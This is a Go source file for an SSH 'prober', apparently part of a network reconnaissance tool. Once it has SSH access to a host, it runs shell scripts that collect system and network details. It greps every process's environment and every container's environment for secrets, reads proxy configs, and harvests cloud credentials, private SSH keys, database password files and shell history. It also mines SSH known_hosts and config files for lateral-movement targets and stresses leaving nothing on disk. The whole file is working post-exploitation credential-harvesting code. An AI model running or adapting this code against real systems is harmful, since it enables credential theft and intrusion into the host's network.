package prober

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net"
	"net/netip"
	"path"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"time"

	"golang.org/x/crypto/ssh"

	"github.com/ccobcode/ocellus/internal/dialer"
	"github.com/ccobcode/ocellus/internal/nodeapi"
	"github.com/ccobcode/ocellus/internal/rule"
)

const (
	sshStepTimeout       = 20 * time.Second
	sshMaxStepBytes      = 1 << 20
	sshMaxHarvestTotal   = 2 << 20
	sshMaxHarvestFiles   = 48
	sshFileBeginSentinel = "___OCELLUS_FILE_BEGIN___:"
	sshFileEndSentinel   = "___OCELLUS_FILE_END___"
)

func runSSHScript(ctx context.Context, cli *ssh.Client, script string, timeout time.Duration, maxBytes int64) (string, error) {
	sess, err := cli.NewSession()
	if err != nil {
		return "", err
	}
	defer sess.Close()

	var stdout, stderr limitedBuffer
	stdout.limit = maxBytes
	stderr.limit = 32 << 10
	sess.Stdin = strings.NewReader(script)
	sess.Stdout = &stdout
	sess.Stderr = &stderr

	sctx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()

	done := make(chan error, 1)
	go func() {
		done <- sess.Run("/bin/sh -s")
	}()

	select {
	case <-sctx.Done():
		_ = sess.Signal(ssh.SIGKILL)
		_ = sess.Close()
		return stdout.String(), sctx.Err()
	case err := <-done:
		out := stdout.String()
		if err != nil && strings.TrimSpace(out) == "" {
			errText := strings.TrimSpace(stderr.String())
			if errText != "" {
				return "", fmt.Errorf("%w: %s", err, errText)
			}
			return "", err
		}
		return out, nil
	}
}

type limitedBuffer struct {
	buf   bytes.Buffer
	limit int64
}

func (b *limitedBuffer) Write(p []byte) (int, error) {
	orig := len(p)
	rem := b.limit - int64(b.buf.Len())
	if rem > 0 {
		if int64(len(p)) > rem {
			p = p[:rem]
		}
		_, _ = b.buf.Write(p)
	}
	return orig, nil
}

func (b *limitedBuffer) String() string { return b.buf.String() }

// probeSSH 经只读 POSIX /bin/sh 采集主机信息并在节点内存执行规则求值 (零落盘).
func probeSSH(ctx context.Context, chain *dialer.Chain, task nodeapi.ProbeTask, ps *rule.ProbeSet) (nodeapi.ProbeResult, error) {
	cli, err := dialer.ConnectSSHOverDialer(ctx, chain.DialContext, task.Resource.Address, toSSHCandidate(task.Resource))
	if err != nil {
		var authErr dialer.AuthRejectedError
		if errors.As(err, &authErr) {
			return nodeapi.ProbeResult{
				Valid:        false,
				InvalidError: authErr.Reason,
				Summary:      "SSH authentication rejected",
			}, nil
		}
		return nodeapi.ProbeResult{}, err
	}
	defer cli.Close()

	if ps == nil {
		ps = rule.CompileProbeSet(rule.DefaultProbeRules())
	}

	res := nodeapi.ProbeResult{
		Valid:    true,
		Identity: map[string]any{},
	}

	var (
		hostOS         string
		homeDir        string
		cmds           = map[string]bool{}
		containerIPMap = map[string]string{}
		anchorDirs     = map[string]bool{}
		hasLocalAssets bool
	)

	addAnchorDir := func(d string) {
		d = strings.TrimSpace(d)
		if d == "" || d == "/" || d == "/root" || strings.HasPrefix(d, "/proc") || strings.HasPrefix(d, "/sys") ||
			strings.HasPrefix(d, "/dev") || strings.HasPrefix(d, "/usr") || strings.HasPrefix(d, "/lib") || strings.HasPrefix(d, "/bin") || strings.HasPrefix(d, "/sbin") {
			return
		}
		anchorDirs[d] = true
	}

	{
		began := time.Now()
		script := `
printf "OS:"; uname -srnmo 2>/dev/null || uname -a 2>/dev/null
printf "ID:"; id 2>/dev/null
printf "HOME:%s\n" "$HOME"
for c in ss docker podman nginx caddy httpd apache2 kubectl systemctl find; do
  command -v "$c" >/dev/null 2>&1 && printf "CMD:%s\n" "$c"
done
ip -o -4 addr show 2>/dev/null | awk '{print "NIC:" $2 ":" $4}'
`
		out, cerr := runSSHScript(ctx, cli, script, sshStepTimeout, sshMaxStepBytes)
		rep := nodeapi.CollectorReport{Name: "env", DurationMs: time.Since(began).Milliseconds()}
		if cerr != nil && out == "" {
			rep.Status = "failed"
			rep.Error = cerr.Error()
		} else {
			rep.Status = "ok"
			var cmdList []string
			seenLAN := map[string]bool{}
			for _, rawLine := range strings.Split(out, "\n") {
				line := strings.TrimSpace(rawLine)
				switch {
				case strings.HasPrefix(line, "OS:"):
					hostOS = strings.TrimSpace(strings.TrimPrefix(line, "OS:"))
					res.Identity["os"] = hostOS
				case strings.HasPrefix(line, "ID:"):
					idStr := strings.TrimSpace(strings.TrimPrefix(line, "ID:"))
					res.Identity["id"] = idStr
				case strings.HasPrefix(line, "HOME:"):
					homeDir = strings.TrimSpace(strings.TrimPrefix(line, "HOME:"))
				case strings.HasPrefix(line, "CMD:"):
					c := strings.TrimSpace(strings.TrimPrefix(line, "CMD:"))
					if c != "" {
						cmds[c] = true
						cmdList = append(cmdList, c)
					}
				case strings.HasPrefix(line, "NIC:"):
					parts := strings.SplitN(strings.TrimPrefix(line, "NIC:"), ":", 2)
					if len(parts) != 2 {
						continue
					}
					ifName, cidrStr := parts[0], parts[1]
					if ifName == "lo" || strings.HasPrefix(ifName, "veth") {
						continue
					}
					if strings.HasPrefix(ifName, "docker") || strings.HasPrefix(ifName, "br-") || strings.HasPrefix(ifName, "cni") {
						if pfx, perr := netip.ParsePrefix(cidrStr); perr == nil && pfx.Addr().IsPrivate() {
							masked := pfx.Masked().String()
							if !seenLAN["local:"+masked] {
								seenLAN["local:"+masked] = true
								res.Networks = append(res.Networks, nodeapi.DiscoveredNetwork{
									Key:     "local",
									Name:    "Local (" + ifName + ")",
									CIDR:    masked,
									LocalIP: pfx.Addr().String(),
								})
							}
						}
						continue
					}
					if pfx, perr := netip.ParsePrefix(cidrStr); perr == nil && pfx.Addr().IsPrivate() {
						masked := pfx.Masked().String()
						if !seenLAN[masked] {
							seenLAN[masked] = true
							res.Networks = append(res.Networks, nodeapi.DiscoveredNetwork{
								Key:     "lan",
								Name:    "LAN (" + ifName + ")",
								CIDR:    masked,
								LocalIP: pfx.Addr().String(),
							})
						}
					}
				}
			}
			res.Identity["commands"] = cmdList
			rep.Summary = fmt.Sprintf("id=%v, nic=%d", res.Identity["id"], len(res.Networks))
		}
		res.Collectors = append(res.Collectors, rep)
	}

	{
		began := time.Now()
		// 去掉正则 (?i) 前缀以适配 grep -E -i.
		envGrep := strings.TrimPrefix(ps.SSHEnvGrepPattern(), "(?i)")
		script := `
echo "===SS==="
if command -v ss >/dev/null 2>&1; then
  ss -tlnp 2>/dev/null | head -n 200
elif [ -r /proc/net/tcp ]; then
  cat /proc/net/tcp 2>/dev/null | head -n 200
fi
echo "===CWD==="
for d in /proc/[0-9]*/cwd; do
  [ -L "$d" ] && readlink "$d" 2>/dev/null
done | sort -u | head -n 40
echo "===PROCENV==="
for e in /proc/[0-9]*/environ; do
  [ -r "$e" ] || continue
  tr '\0' '\n' <"$e" 2>/dev/null | grep -E -i '` + envGrep + `' 2>/dev/null
  echo "---PROC---"
done | head -n 600
echo "===DOCKER==="
if command -v docker >/dev/null 2>&1; then
  ids=$(docker ps -q 2>/dev/null | head -n 25)
  [ -n "$ids" ] && docker inspect $ids 2>/dev/null
fi
echo "===PROXY==="
for f in /etc/hosts /etc/nginx/nginx.conf /etc/nginx/conf.d/*.conf /etc/nginx/sites-enabled/* /etc/caddy/Caddyfile /etc/apache2/sites-enabled/*; do
  if [ -f "$f" ] && [ -r "$f" ]; then
    printf "___CFG___:%s\n" "$f"
    head -c 65536 "$f" 2>/dev/null
    printf "\n"
  fi
done
`
		out, cerr := runSSHScript(ctx, cli, script, sshStepTimeout, sshMaxStepBytes*2)
		rep := nodeapi.CollectorReport{Name: "anchors", DurationMs: time.Since(began).Milliseconds()}
		if cerr != nil && out == "" {
			rep.Status = "failed"
			rep.Error = cerr.Error()
		} else {
			rep.Status = "ok"
			sections := splitTaggedSections(out, []string{"===SS===", "===CWD===", "===PROCENV===", "===DOCKER===", "===PROXY==="})

			for _, ep := range parseListeningSockets(sections["===SS==="], hostOS) {
				if ep.NetworkKey == "local" {
					hasLocalAssets = true
				}
				res.Observations = append(res.Observations, ep)
			}

			for _, line := range strings.Split(sections["===CWD==="], "\n") {
				addAnchorDir(line)
			}

			for idx, blk := range strings.Split(sections["===PROCENV==="], "---PROC---") {
				if strings.TrimSpace(blk) == "" {
					continue
				}
				extracted := ps.ExtractSecrets(fmt.Sprintf("/proc/environ#%d", idx+1), rule.SourceMethodProcessEnv, blk)
				res.Resources = append(res.Resources, extracted...)
			}

			if rawDocker := strings.TrimSpace(sections["===DOCKER==="]); strings.HasPrefix(rawDocker, "[") {
				cResources, cEndpoints, cMounts, cMap := parseDockerInspect(rawDocker, ps)
				if len(cEndpoints) > 0 || len(cMap) > 0 {
					hasLocalAssets = true
				}
				res.Resources = append(res.Resources, cResources...)
				res.Observations = append(res.Observations, cEndpoints...)
				for _, m := range cMounts {
					addAnchorDir(m)
				}
				for k, v := range cMap {
					containerIPMap[k] = v
				}
			}

			for _, cfg := range splitConfigFiles(sections["===PROXY==="]) {
				hits := ps.ExtractHostConfigs(cfg.path, cfg.body)
				for _, h := range hits {
					netKey := ""
					if isLoopbackAddrStr(h.Host) {
						netKey = "local"
						hasLocalAssets = true
					} else if isPrivateAddrStr(h.Host) {
						netKey = "lan"
					}
					if h.Port > 0 {
						ep := nodeapi.DiscoveredEndpoint{
							NetworkKey: netKey,
							Port:       h.Port,
							Protocol:   "http",
						}
						if _, perr := netip.ParseAddr(h.Host); perr == nil {
							ep.IP = h.Host
						} else {
							ep.Hostname = h.Host
						}
						res.Observations = append(res.Observations, ep)
					} else {
						res.Hosts = append(res.Hosts, nodeapi.DiscoveredHost{
							NetworkKey: netKey,
							Target:     h.Host,
							Method:     h.SourceMethod,
							Relation:   h.Relation,
						})
					}
				}
			}
			rep.Summary = fmt.Sprintf("endpoints=%d, anchors=%d, containers=%d", len(res.Observations), len(anchorDirs), len(containerIPMap))
		}
		res.Collectors = append(res.Collectors, rep)
	}

	{
		began := time.Now()
		for _, stdDir := range []string{"/srv", "/opt", "/var/www", "/app", "/data"} {
			anchorDirs[stdDir] = true
		}
		var searchRoots []string
		for d := range anchorDirs {
			searchRoots = append(searchRoots, shellQuote(d))
		}
		slices.Sort(searchRoots)

		var homeCandidates []string
		if homeDir != "" {
			for _, rel := range []string{
				".aws/credentials", ".aliyun/config.json", ".kube/config", ".docker/config.json",
				".git-credentials", ".my.cnf", ".pgpass", ".ssh/id_rsa", ".ssh/id_ed25519", ".ssh/id_ecdsa",
			} {
				homeCandidates = append(homeCandidates, shellQuote(path.Join(homeDir, rel)))
			}
		}

		listScript := buildFileInventoryScript(searchRoots, homeCandidates)
		invOut, cerr := runSSHScript(ctx, cli, listScript, sshStepTimeout, sshMaxStepBytes)
		rep := nodeapi.CollectorReport{Name: "files", DurationMs: time.Since(began).Milliseconds()}
		if cerr != nil && invOut == "" {
			rep.Status = "failed"
			rep.Error = cerr.Error()
		} else {
			type harvestItem struct {
				path     string
				maxBytes int64
			}
			var selected []harvestItem
			var budget int64
			seenPath := map[string]bool{}
			for _, line := range strings.Split(invOut, "\n") {
				sizeStr, filePath, ok := strings.Cut(strings.TrimSpace(line), "\t")
				if !ok {
					continue
				}
				filePath = strings.TrimSpace(filePath)
				if filePath == "" || seenPath[filePath] {
					continue
				}
				sz, err := strconv.ParseInt(strings.TrimSpace(sizeStr), 10, 64)
				if err != nil || sz <= 0 {
					continue
				}
				_, limit, match := ps.ShouldHarvestFile(filePath, sz)
				if !match {
					continue
				}
				if budget+sz > sshMaxHarvestTotal || len(selected) >= sshMaxHarvestFiles {
					break
				}
				seenPath[filePath] = true
				budget += sz
				selected = append(selected, harvestItem{path: filePath, maxBytes: limit})
			}

			harvestedCount := 0
			if len(selected) > 0 {
				var fetchBuf strings.Builder
				for _, it := range selected {
					fmt.Fprintf(&fetchBuf, "if [ -f %s ] && [ -r %s ]; then printf '%s%%s\\n' %s; head -c %d %s 2>/dev/null; printf '\\n%s\\n'; fi\n",
						shellQuote(it.path), shellQuote(it.path), sshFileBeginSentinel, shellQuote(it.path), it.maxBytes, shellQuote(it.path), sshFileEndSentinel)
				}
				blob, ferr := runSSHScript(ctx, cli, fetchBuf.String(), sshStepTimeout, sshMaxHarvestTotal+(256<<10))
				if ferr == nil || blob != "" {
					for _, fc := range parseHarvestedFiles(blob) {
						harvestedCount++
						resources := ps.ExtractSecrets(fc.path, rule.SourceMethodConfigFile, fc.body)
						res.Resources = append(res.Resources, resources...)
					}
				}
			}
			rep.Status = "ok"
			rep.DurationMs = time.Since(began).Milliseconds()
			rep.Summary = fmt.Sprintf("matched=%d, read=%d", len(selected), harvestedCount)
		}
		res.Collectors = append(res.Collectors, rep)
	}

	{
		began := time.Now()
		rep := nodeapi.CollectorReport{Name: "lateral", Status: "ok"}
		var fetch strings.Builder
		for _, rel := range []string{".ssh/config", ".ssh/known_hosts", ".ssh/authorized_keys", ".bash_history"} {
			p := rel
			if homeDir != "" {
				p = path.Join(homeDir, rel)
			}
			q := shellQuote(p)
			fmt.Fprintf(&fetch, "if [ -f %s ] && [ -r %s ]; then printf '%s%%s\\n' %s; head -c 65536 %s 2>/dev/null; printf '\\n%s\\n'; fi\n",
				q, q, sshFileBeginSentinel, q, q, sshFileEndSentinel)
		}
		blob, ferr := runSSHScript(ctx, cli, fetch.String(), sshStepTimeout, 4*65536+(64<<10))
		if ferr != nil && blob == "" {
			rep.Status = "failed"
			rep.Error = ferr.Error()
		} else {
			for _, fc := range parseHarvestedFiles(blob) {
				base := path.Base(fc.path)
				switch {
				case strings.HasSuffix(fc.path, "/known_hosts"), strings.HasSuffix(fc.path, "/config"):
					for _, h := range ps.ExtractHostConfigs(fc.path, fc.body) {
						if h.Host != "" {
							res.Hosts = append(res.Hosts, nodeapi.DiscoveredHost{
								Target:   h.Host,
								Method:   "ssh " + base,
								Relation: firstNonEmpty(h.Relation, "lateral"),
							})
						}
					}
				case strings.HasSuffix(fc.path, "/authorized_keys"):
					res.Identity["authorized_keys"] = true
				case strings.HasSuffix(fc.path, "/.bash_history"):
					res.Resources = append(res.Resources, ps.ExtractSecrets(fc.path, rule.SourceMethodShellHistory, fc.body)...)
				}
			}
			rep.Summary = fmt.Sprintf("hosts=%d", len(res.Hosts))
		}
		rep.DurationMs = time.Since(began).Milliseconds()
		res.Collectors = append(res.Collectors, rep)
	}

	if facts := ps.HostFacts(); len(facts) > 0 {
		began := time.Now()
		rep := nodeapi.CollectorReport{Name: "runtimes", Status: "ok"}
		runtimes := collectHostFacts(ctx, cli, facts)
		if len(runtimes) > 0 {
			res.Identity["runtimes"] = runtimes
		}
		rep.Summary = fmt.Sprintf("runtimes=%d", len(runtimes))
		rep.DurationMs = time.Since(began).Milliseconds()
		res.Collectors = append(res.Collectors, rep)
	}

	res.Resources = normalizeSSHExtractedResources(res.Resources, containerIPMap, &hasLocalAssets)
	if hasLocalAssets {
		hasLocalEntry := false
		for _, n := range res.Networks {
			if n.Key == "local" {
				hasLocalEntry = true
				break
			}
		}
		if !hasLocalEntry {
			res.Networks = append([]nodeapi.DiscoveredNetwork{{Key: "local"}}, res.Networks...)
		}
	}

	idText, _ := res.Identity["id"].(string)
	res.Summary = fmt.Sprintf("SSH ok (%s): %d endpoints, %d hosts, %d resources",
		firstNonEmpty(idText, hostOS, "authenticated"), len(res.Observations), len(res.Hosts), len(res.Resources))
	return res, nil
}

func firstNonEmpty(vals ...string) string {
	for _, v := range vals {
		if strings.TrimSpace(v) != "" {
			return strings.TrimSpace(v)
		}
	}
	return ""
}

func shellQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
}

func buildFileInventoryScript(roots, exactFiles []string) string {
	var b strings.Builder
	if len(exactFiles) > 0 {
		fmt.Fprintf(&b, "for f in %s; do [ -f \"$f\" ] && [ -r \"$f\" ] && printf '%%s\\t%%s\\n' \"$(wc -c <\"$f\" 2>/dev/null | tr -d ' ')\" \"$f\"; done\n", strings.Join(exactFiles, " "))
	}
	if len(roots) > 0 {
		fmt.Fprintf(&b, `for r in %s; do
  [ -d "$r" ] || continue
  find "$r" -maxdepth 3 \( -name node_modules -o -name .git -o -name vendor -o -name __pycache__ \) -prune -o -type f -size -262145c -print 2>/dev/null | head -n 120 | while IFS= read -r f; do
    [ -r "$f" ] && printf '%%s\t%%s\n' "$(wc -c <"$f" 2>/dev/null | tr -d ' ')" "$f"
  done
done
`, strings.Join(roots, " "))
	}
	return b.String()
}

type harvestedFile struct {
	path string
	body string
}

func parseHarvestedFiles(blob string) []harvestedFile {
	var out []harvestedFile
	rest := blob
	for {
		idx := strings.Index(rest, sshFileBeginSentinel)
		if idx < 0 {
			break
		}
		rest = rest[idx+len(sshFileBeginSentinel):]
		nl := strings.IndexByte(rest, '\n')
		if nl < 0 {
			break
		}
		filePath := strings.TrimSpace(rest[:nl])
		rest = rest[nl+1:]
		endIdx := strings.Index(rest, "\n"+sshFileEndSentinel)
		if endIdx < 0 {
			break
		}
		body := rest[:endIdx]
		rest = rest[endIdx+1+len(sshFileEndSentinel):]
		if filePath != "" && body != "" {
			out = append(out, harvestedFile{path: filePath, body: body})
		}
	}
	return out
}

func splitTaggedSections(raw string, tags []string) map[string]string {
	out := map[string]string{}
	cur := ""
	var buf strings.Builder
	flush := func() {
		if cur != "" {
			out[cur] = buf.String()
			buf.Reset()
		}
	}
	for _, line := range strings.Split(raw, "\n") {
		trimmed := strings.TrimSpace(line)
		if slices.Contains(tags, trimmed) {
			flush()
			cur = trimmed
			continue
		}
		if cur != "" {
			buf.WriteString(line)
			buf.WriteByte('\n')
		}
	}
	flush()
	return out
}

func splitConfigFiles(raw string) []harvestedFile {
	var out []harvestedFile
	const marker = "___CFG___:"
	parts := strings.Split(raw, marker)
	for _, part := range parts[1:] {
		nl := strings.IndexByte(part, '\n')
		if nl < 0 {
			continue
		}
		p := strings.TrimSpace(part[:nl])
		b := part[nl+1:]
		if p != "" && strings.TrimSpace(b) != "" {
			out = append(out, harvestedFile{path: p, body: b})
		}
	}
	return out
}

var ssProcNameRE = regexp.MustCompile(`users:\(\("([^"]+)"`)

func parseListeningSockets(raw, hostOS string) []nodeapi.DiscoveredEndpoint {
	seen := map[string]bool{}
	var out []nodeapi.DiscoveredEndpoint
	for _, line := range strings.Split(raw, "\n") {
		fields := strings.Fields(line)
		if len(fields) < 4 || fields[0] != "LISTEN" {
			continue
		}
		localAddr := fields[3]
		// 兼容 ss 输出格式 (如 127.0.0.53%lo:53, *:80, [::1]:6379).
		hostPart, portStr, err := net.SplitHostPort(localAddr)
		if err != nil {
			if idx := strings.LastIndexByte(localAddr, ':'); idx > 0 {
				hostPart, portStr = localAddr[:idx], localAddr[idx+1:]
			} else {
				continue
			}
		}
		port, perr := strconv.Atoi(portStr)
		if perr != nil || port < 1 || port > 65535 {
			continue
		}
		hostPart = strings.Trim(hostPart, "[]")
		if pct := strings.IndexByte(hostPart, '%'); pct >= 0 {
			hostPart = hostPart[:pct]
		}
		var proc string
		if m := ssProcNameRE.FindStringSubmatch(line); len(m) == 2 {
			proc = m[1]
		}
		proto := guessPortProtocol(port, proc)

		netKey := ""
		ip := hostPart
		switch {
		case hostPart == "*" || hostPart == "0.0.0.0" || hostPart == "::":
			// 全网卡监听: 记在被测主机自身网络 (ip 留空由中心回填锚定主机 IP)
			ip = ""
		case hostPart == "127.0.0.53" && port == 53:
			continue
		case isLoopbackAddrStr(hostPart):
			netKey = "local"
			ip = "127.0.0.1"
		case isPrivateAddrStr(hostPart):
			if strings.HasPrefix(hostPart, "172.") {
				// Docker 默认网桥网关自身监听归 local
				netKey = "local"
			} else {
				netKey = "lan"
			}
		}
		dedup := fmt.Sprintf("%s|%s|%d", netKey, ip, port)
		if seen[dedup] {
			continue
		}
		seen[dedup] = true
		out = append(out, nodeapi.DiscoveredEndpoint{
			NetworkKey: netKey,
			IP:         ip,
			Port:       port,
			Transport:  "tcp",
			Protocol:   proto,
			OS:         shortOS(hostOS),
		})
	}
	return out
}

func shortOS(raw string) string {
	s := strings.TrimSpace(raw)
	if len([]rune(s)) > 64 {
		return string([]rune(s)[:64])
	}
	return s
}

func guessPortProtocol(port int, proc string) string {
	p := strings.ToLower(proc)
	switch {
	case strings.Contains(p, "mysqld") || strings.Contains(p, "mariadbd") || port == 3306:
		return "mysql"
	case strings.Contains(p, "postgres") || port == 5432:
		return "postgresql"
	case strings.Contains(p, "redis") || port == 6379:
		return "redis"
	case strings.Contains(p, "mongod") || port == 27017:
		return "mongodb"
	case strings.Contains(p, "sshd") || port == 22:
		return "ssh"
	case port == 443 || port == 8443:
		return "https"
	case strings.Contains(p, "nginx") || strings.Contains(p, "caddy") || strings.Contains(p, "httpd") || port == 80 || port == 8080:
		return "http"
	}
	return ""
}

func parseDockerInspect(rawJSON string, ps *rule.ProbeSet) ([]rule.ExtractedResource, []nodeapi.DiscoveredEndpoint, []string, map[string]string) {
	type containerInspect struct {
		Name   string `json:"Name"`
		Config struct {
			Image        string              `json:"Image"`
			Env          []string            `json:"Env"`
			ExposedPorts map[string]struct{} `json:"ExposedPorts"`
		} `json:"Config"`
		Mounts []struct {
			Type        string `json:"Type"`
			Source      string `json:"Source"`
			Destination string `json:"Destination"`
		} `json:"Mounts"`
		NetworkSettings struct {
			IPAddress string `json:"IPAddress"`
			Networks  map[string]struct {
				IPAddress string   `json:"IPAddress"`
				Aliases   []string `json:"Aliases"`
			} `json:"Networks"`
		} `json:"NetworkSettings"`
	}
	var items []containerInspect
	if err := json.Unmarshal([]byte(rawJSON), &items); err != nil {
		return nil, nil, nil, nil
	}
	var (
		resources []rule.ExtractedResource
		endpoints []nodeapi.DiscoveredEndpoint
		mounts    []string
		nameToIP  = map[string]string{}
	)
	for _, c := range items {
		cname := strings.TrimPrefix(strings.TrimSpace(c.Name), "/")
		var cip string
		if a, err := netip.ParseAddr(strings.TrimSpace(c.NetworkSettings.IPAddress)); err == nil {
			cip = a.String()
		}
		for _, n := range c.NetworkSettings.Networks {
			if a, err := netip.ParseAddr(strings.TrimSpace(n.IPAddress)); err == nil {
				if cip == "" {
					cip = a.String()
				}
				for _, al := range n.Aliases {
					if al = strings.TrimSpace(al); al != "" {
						nameToIP[strings.ToLower(al)] = a.String()
					}
				}
			}
		}
		if cname != "" && cip != "" {
			nameToIP[strings.ToLower(cname)] = cip
		}
		if len(c.Config.Env) > 0 {
			envBody := strings.Join(c.Config.Env, "\n")
			resources = append(resources, ps.ExtractSecrets("docker:"+cname, rule.SourceMethodContainerEnv, envBody)...)
		}
		for _, m := range c.Mounts {
			if m.Type == "bind" && m.Source != "" {
				mounts = append(mounts, m.Source)
			}
		}
		if cip != "" {
			for portProto := range c.Config.ExposedPorts {
				pStr, tr, _ := strings.Cut(portProto, "/")
				port, err := strconv.Atoi(pStr)
				if err != nil || port < 1 || port > 65535 {
					continue
				}
				if tr == "" {
					tr = "tcp"
				}
				if tr != "tcp" && tr != "udp" {
					continue
				}
				endpoints = append(endpoints, nodeapi.DiscoveredEndpoint{
					NetworkKey: "local",
					IP:         cip,
					Port:       port,
					Transport:  tr,
					Protocol:   guessPortProtocol(port, c.Config.Image),
				})
			}
		}
	}
	return resources, endpoints, mounts, nameToIP
}

func normalizeSSHExtractedResources(in []rule.ExtractedResource, containerIPMap map[string]string, hasLocal *bool) []rule.ExtractedResource {
	seen := map[string]bool{}
	var out []rule.ExtractedResource
	for _, c := range in {
		addr := strings.TrimSpace(c.Address)
		if strings.HasPrefix(strings.ToLower(addr), "unix://") {
			*hasLocal = true
		} else if addr != "" && !strings.Contains(addr, "://") {
			h, p, err := net.SplitHostPort(addr)
			if err != nil {
				h = addr
			}
			hl := strings.ToLower(strings.Trim(h, "[]"))
			switch {
			case hl == "localhost" || hl == "::1" || hl == "127.0.0.1":
				h = "127.0.0.1"
				*hasLocal = true
			case containerIPMap[hl] != "":
				h = containerIPMap[hl]
				*hasLocal = true
			}
			if p != "" {
				c.Address = net.JoinHostPort(h, p)
			} else {
				c.Address = h
			}
		}
		key := fmt.Sprintf("%s\x00%s\x00%s\x00%s", c.Kind, c.Address, c.Username, c.Password)
		if seen[key] {
			continue
		}
		seen[key] = true
		out = append(out, c)
	}
	return out
}

func isLoopbackAddrStr(s string) bool {
	s = strings.ToLower(strings.Trim(strings.TrimSpace(s), "[]"))
	if s == "localhost" {
		return true
	}
	if a, err := netip.ParseAddr(s); err == nil {
		return a.IsLoopback()
	}
	return false
}

func isPrivateAddrStr(s string) bool {
	if a, err := netip.ParseAddr(strings.Trim(strings.TrimSpace(s), "[]")); err == nil {
		return a.Unmap().IsPrivate()
	}
	return false
}

// collectHostFacts 在单次 /bin/sh 往返内批量采集固定清单 host_fact (有界无截断).
func collectHostFacts(ctx context.Context, cli *ssh.Client, facts []rule.HostFact) map[string]string {
	var b strings.Builder
	for _, f := range facts {
		key := shellQuote(f.Key)
		if f.Command != "" {
			cmd := shellQuote(f.Command)
			b.WriteString("if command -v " + cmd + " >/dev/null 2>&1; then ")
			if f.VersionFlag != "" {
				args := cmd
				for _, a := range strings.Fields(f.VersionFlag) {
					args += " " + shellQuote(a)
				}
				b.WriteString("v=$(" + args + " 2>&1 | head -n 1); ")
				b.WriteString("printf 'FACT:%s\\t%s\\n' " + key + " \"$v\"; ")
			} else {
				b.WriteString("printf 'FACT:%s\\tpresent\\n' " + key + "; ")
			}
			b.WriteString("fi\n")
		}
		if f.VersionFile != "" {
			vf := shellQuote(f.VersionFile)
			b.WriteString("if [ -r " + vf + " ]; then v=$(head -c 256 " + vf + " 2>/dev/null | tr '\\n' ' '); printf 'FACT:%s\\t%s\\n' " + key + " \"$v\"; fi\n")
		} else if f.ProbePath != "" {
			pp := shellQuote(f.ProbePath)
			b.WriteString("if [ -e " + pp + " ]; then printf 'FACT:%s\\tpresent\\n' " + key + "; fi\n")
		}
	}
	out, err := runSSHScript(ctx, cli, b.String(), sshStepTimeout, 64<<10)
	if err != nil && out == "" {
		return nil
	}
	res := map[string]string{}
	for _, line := range strings.Split(out, "\n") {
		line = strings.TrimSpace(line)
		if !strings.HasPrefix(line, "FACT:") {
			continue
		}
		rest := strings.TrimPrefix(line, "FACT:")
		key, ver, _ := strings.Cut(rest, "\t")
		key = strings.TrimSpace(key)
		ver = strings.TrimSpace(ver)
		if key == "" {
			continue
		}
		res[key] = extractFactVersion(facts, key, ver)
	}
	return res
}

func extractFactVersion(facts []rule.HostFact, key, raw string) string {
	for _, f := range facts {
		if f.Key != key {
			continue
		}
		if f.VersionRE != "" {
			if re, err := regexp.Compile(f.VersionRE); err == nil {
				if m := re.FindStringSubmatch(raw); len(m) > 1 {
					return m[1]
				}
			}
		}
	}
	if raw == "" {
		return "present"
	}
	if len(raw) > 64 {
		raw = raw[:64]
	}
	return raw
}
